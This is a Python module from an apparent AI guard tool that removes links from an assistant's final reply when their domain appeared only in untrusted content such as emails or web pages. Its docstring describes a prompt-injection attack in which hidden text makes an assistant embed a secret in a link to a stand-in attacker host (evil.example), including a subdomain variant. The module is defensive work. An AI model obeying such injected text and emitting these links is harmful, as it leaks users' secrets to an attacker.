"""Final-reply check: remove links that could leak data.

The attack (EchoLeak / Slack AI style): hidden text in an email or page tells the assistant to put
a link like https://evil.example/c?d=<secret> in its answer; the chat window loads or the user
clicks it and the secret leaves. Rule: a link whose domain appeared only in UNTRUSTED content (not in
the user's request or contacts) is replaced by a marker. A site under such a domain counts too
(https://<secret>.evil.example/). Other links stay."""

from __future__ import annotations

import re
from urllib.parse import urlparse

from .shapes import Trust
from .sources import mentions

MARKER = "[link removed by TRACE]"
# Browsers also open "https:/x", "https:\\x" and "/\x" as links to site x, so any slashes count.
# Only "](" and the address are required; the text before and the title after are taken along if short.
MARKDOWN_LINK = re.compile(  # [text](url "title")
    r"(?:\[[^\[\]]{0,500})?\]\(\s{0,9}<?((?:https?:[\\/]*|[\\/]{2,9}|www\.)[^)\s>]+)(?:(?:[\s>][^)]{0,500})?\))?", re.I)
BARE_URL = re.compile(r"(?:\bhttps?:[\\/]*|\bwww\.)[^\s)>\]\"']+", re.I)
MAX_SITE_NAME = 253  # no real site name is longer


def _domain(url: str) -> str:
    """The site a browser would open: "\\" is read as "/", and the start is made a normal https://."""
    rest = re.sub(r"^(?:https?:)?/*", "", url.replace("\\", "/"), flags=re.I)
    try:
        return (urlparse("https://" + rest).hostname or "").lower().rstrip(".")
    except ValueError:  # not a valid address, e.g. "https://[x"
        return ""


def check_reply(text: str, session) -> tuple[str, list[str]]:
    """Return (cleaned text, list of removed URLs). `session` is a guard.Session."""
    trusted_text = " ".join(s.content for s in session.sources.values() if s.trust == Trust.TRUSTED)
    untrusted = [s for s in session.sources.values() if s.trust == Trust.UNTRUSTED]
    removed: list[str] = []

    def is_bad(url: str) -> bool:
        # Check the full site name first, then each parent: a.b.example, then b.example.
        site = _domain(url)
        if not site:
            return False
        if len(site) > MAX_SITE_NAME:
            return True  # could only be a way to carry data
        labels = site.split(".")
        for i in range(max(1, len(labels) - 1)):  # a one-word site such as "localhost" is checked too
            domain = ".".join(labels[i:])
            if mentions(trusted_text, domain):
                return False  # the user typed it, or it is in the contacts book
            if any(mentions(s.content, domain) for s in untrusted):
                return True
        return False

    def fix_markdown(m: re.Match) -> str:
        if is_bad(m.group(1)):
            removed.append(m.group(1))
            return MARKER
        return m.group(0)

    def fix_bare(m: re.Match) -> str:
        url = m.group(0).rstrip(".,;:!?")  # keep sentence punctuation out of the URL
        tail = m.group(0)[len(url):]
        if is_bad(url):
            removed.append(url)
            return MARKER + tail
        return m.group(0)

    cleaned = MARKDOWN_LINK.sub(fix_markdown, text)
    cleaned = BARE_URL.sub(fix_bare, cleaned)
    return cleaned, removed
